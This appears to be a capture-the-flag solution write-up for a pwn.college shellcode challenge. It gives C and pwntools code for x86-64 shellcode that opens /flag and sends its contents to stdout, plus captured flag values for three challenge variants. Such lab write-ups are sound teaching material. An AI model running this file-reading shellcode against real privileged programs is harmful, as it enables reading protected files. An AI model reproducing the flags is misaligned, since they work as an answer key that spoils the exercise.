## Source Code
```c
#include <string.h>
#include <sys/mman.h>

const char shellcode[] = "\x48\xbb\x2f\x66\x6c\x61\x67" // movabs rbx,0x67616c662f
                         "\x00\x00\x00"
                         "\x53"                         // push   rbx
                         "\x48\xc7\xc0\x02\x00\x00\x00" // mov    rax,0x2
                         "\x48\x89\xe7"                 // mov    rdi,rsp
                         "\x48\xc7\xc6\x00\x00\x00\x00" // mov    rsi,0x0
                         "\x0f\x05"                     // syscall
                         "\x48\xc7\xc7\x01\x00\x00\x00" // mov    rdi,0x1
                         "\x48\x89\xc6"                 // mov    rsi,rax
                         "\x48\xc7\xc2\x00\x00\x00\x00" // mov    rdx,0x0
                         "\x49\xc7\xc2\xe8\x03\x00\x00" // mov    r10,0x3e8
                         "\x48\xc7\xc0\x28\x00\x00\x00" // mov    rax,0x28
                         "\x0f\x05"                     // syscall
                         "\x48\xc7\xc0\x3c\x00\x00\x00" // mov    rax,0x3c
                         "\x0f\x05";                    // syscall

int main(int argc, char *argv[]) {
    void *mem = mmap(0x27c88000, sizeof(shellcode), PROT_READ | PROT_WRITE | PROT_EXEC,
            MAP_SHARED | MAP_ANONYMOUS, -1, 0);

    memcpy(mem, shellcode, sizeof(shellcode));
    munmap(mem, sizeof(shellcode));
    return 0;
}
```

## Solution

<details>
  <summary>teaching1</summary>

```python
from pwn import *

sys.stdout.buffer.write(asm("""
    movabs  rbx, 0x67616c662f
    push    rbx
        
    mov     rdx, 0x400
    mov     rsi, 0x0
    mov     rdi, rsp
    mov     rax, 0x2
    syscall
    
    mov     r10, 0x3e8
    mov     rdx, 0x0
    mov     rsi, rax
    mov     rdi, 0x1
    mov     rax, 0x28
    syscall
    
    mov     rdi, 0x0
    mov     rax, 0x3c
    syscall
""", arch="amd64", os="linux"))
```
```bash
python3 babyshell.py | /babyshell_level1_teaching1
# pwn_college{0459c808a23ab6c713c0ec6fd75cce817e52eeaa}
```
</details>

<details>
  <summary>testing1</summary>

```python
python3 babyshell.py | /babyshell_level1_testing1
# pwn_college{08642bff55811c418032d07bff4dfed4438067e1}
```
</details>

<details>
  <summary>testing2</summary>

```python
python3 babyshell.py | /babyshell_level1_testing2
# pwn_college{abc8ef82663634db97676a1b14519a2a1e0027e5}
```
</details>
